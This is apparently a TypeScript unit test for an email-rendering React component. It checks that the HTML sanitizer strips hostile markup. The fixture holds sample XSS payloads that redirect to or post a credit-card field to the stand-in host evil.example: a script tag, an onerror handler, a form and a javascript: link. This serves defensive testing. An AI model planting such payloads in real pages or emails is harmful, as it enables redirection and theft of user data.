import assert from 'node:assert/strict';
import { before, describe, it } from 'node:test';

import { JSDOM } from 'jsdom';

const dom = new JSDOM('<!doctype html><html><body></body></html>', { url: 'https://example.com' });
Object.assign(globalThis, {
  window: dom.window,
  document: dom.window.document,
  HTMLElement: dom.window.HTMLElement,
  // processEmailHtml walks the sanitized tree with the DOM API and the
  // quote splitter reads Node.DOCUMENT_POSITION_* off the global Node.
  Node: dom.window.Node,
  NodeFilter: dom.window.NodeFilter,
  DOMParser: dom.window.DOMParser,
  MutationObserver: dom.window.MutationObserver,
  getComputedStyle: dom.window.getComputedStyle,
  // React 19 event plumbing must see the jsdom classes, not Node's built-ins.
  Event: dom.window.Event,
  CustomEvent: dom.window.CustomEvent,
  IS_REACT_ACT_ENVIRONMENT: true,
});
Object.defineProperty(globalThis, 'navigator', { value: dom.window.navigator, configurable: true, writable: true });

let testing: typeof import('@testing-library/react');
let HtmlEmailBody: typeof import('./HtmlEmailBody').HtmlEmailBody;
before(async () => {
  testing = await import('@testing-library/react');
  HtmlEmailBody = (await import('./HtmlEmailBody')).HtmlEmailBody;
});

// Raw hostile body: each of the four payloads PURIFY_CONFIG must strip, plus a
// harmless heading that must SURVIVE (the frame is not allowed to go blank).
const DIRTY_HTML = [
  '<!doctype html><html><head><style>body{font-size:14px}</style></head><body>',
  '<h1>Hi Alice</h1>',
  '<script>top.location="https://evil.example/steal"</script>',
  '<img src="x" onerror="top.location=\'https://evil.example/steal\'">',
  '<form action="https://evil.example/collect"><input name="cc"></form>',
  '<a href="javascript:top.location=\'https://evil.example/steal\'">open</a>',
  '</body></html>',
].join('');

describe('HtmlEmailBody sanitizer (PURIFY_CONFIG)', () => {
  it('strips a script tag, an onerror attribute, a form and a javascript: link', async () => {
    const { render, waitFor, cleanup } = testing;
    render(
      <HtmlEmailBody
        html={DIRTY_HTML}
        senderAddress="alice@example.com"
        attachments={[]}
        resolveCidUrl={async () => 'blob:https://example.com/none'}
      />,
    );
    try {
      await waitFor(
        () => {
          const frame = document.querySelector('iframe');
          assert.ok(frame, 'content iframe rendered');
          const srcdoc = frame.getAttribute('srcdoc') ?? '';
          assert.match(srcdoc, /Hi Alice/, 'the real body text survives sanitization');
          assert.doesNotMatch(srcdoc, /<script/i, 'script tag is stripped');
          assert.doesNotMatch(srcdoc, /onerror/i, 'onerror attribute is stripped');
          assert.doesNotMatch(srcdoc, /<form/i, 'form is stripped');
          assert.doesNotMatch(srcdoc, /javascript:/i, 'javascript: link is stripped');
        },
        { timeout: 5_000 },
      );
    } finally {
      cleanup();
    }
  });
});
